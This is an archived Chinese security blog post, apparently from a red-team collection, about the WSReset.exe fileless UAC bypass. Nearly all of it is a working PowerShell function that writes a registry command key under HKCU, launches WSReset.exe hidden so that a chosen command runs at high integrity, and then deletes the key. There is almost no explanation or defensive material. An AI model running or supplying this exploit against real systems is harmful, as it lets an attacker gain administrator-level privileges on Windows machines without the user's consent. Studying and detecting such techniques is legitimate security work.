---
title: WSReset-uac
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/WSReset-uac.html
published_at: '2019-08-08'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- windows
- ATT&CK
summary: https://www.activecyber.us/activelabs/windows-uac-bypass 12345678910111213141516171819202122232425262728293031323334353637383940414243<#.SYNOPSISFileless
  UAC By...
license: 版权归原作者所有
content_hash: sha256:413a37468a5e17e8153e1e2633265c7fd147dc8645aabd3d2d8d996e72578345
---

> **原文标题**：WSReset-uac
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/WSReset-uac.html>
> **发布日期**：2019-08-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1565263549978.jpg)

<https://www.activecyber.us/activelabs/windows-uac-bypass>

```stylus
<#
.SYNOPSIS
Fileless UAC Bypass by Abusing Shell API

Author: Hashim Jawad of ACTIVELabs

.PARAMETER Command
Specifies the command you would like to run in high integrity context.

.EXAMPLE
Invoke-WSResetBypass -Command "C:\Windows\System32\cmd.exe /c start cmd.exe"

This will effectivly start cmd.exe in high integrity context.

.NOTES
This UAC bypass has been tested on the following:
 - Windows 10 Version 1803 OS Build 17134.590
 - Windows 10 Version 1809 OS Build 17763.316
#>

function Invoke-WSResetBypass {
      Param (
      [String]$Command = "C:\Windows\System32\cmd.exe /c start cmd.exe"
      )

      $CommandPath = "HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2\Shell\open\command"
      $filePath = "HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2\Shell\open\command"
      New-Item $CommandPath -Force | Out-Null
      New-ItemProperty -Path $CommandPath -Name "DelegateExecute" -Value "" -Force | Out-Null
      Set-ItemProperty -Path $CommandPath -Name "(default)" -Value $Command -Force -ErrorAction SilentlyContinue | Out-Null
      Write-Host "[+] Registry entry has been created successfully!"

      $Process = Start-Process -FilePath "C:\Windows\System32\WSReset.exe" -WindowStyle Hidden
      Write-Host "[+] Starting WSReset.exe"

      Write-Host "[+] Triggering payload.."
      Start-Sleep -Seconds 5

      if (Test-Path $filePath) {
      Remove-Item $filePath -Recurse -Force
      Write-Host "[+] Cleaning up registry entry"
      }
}
```
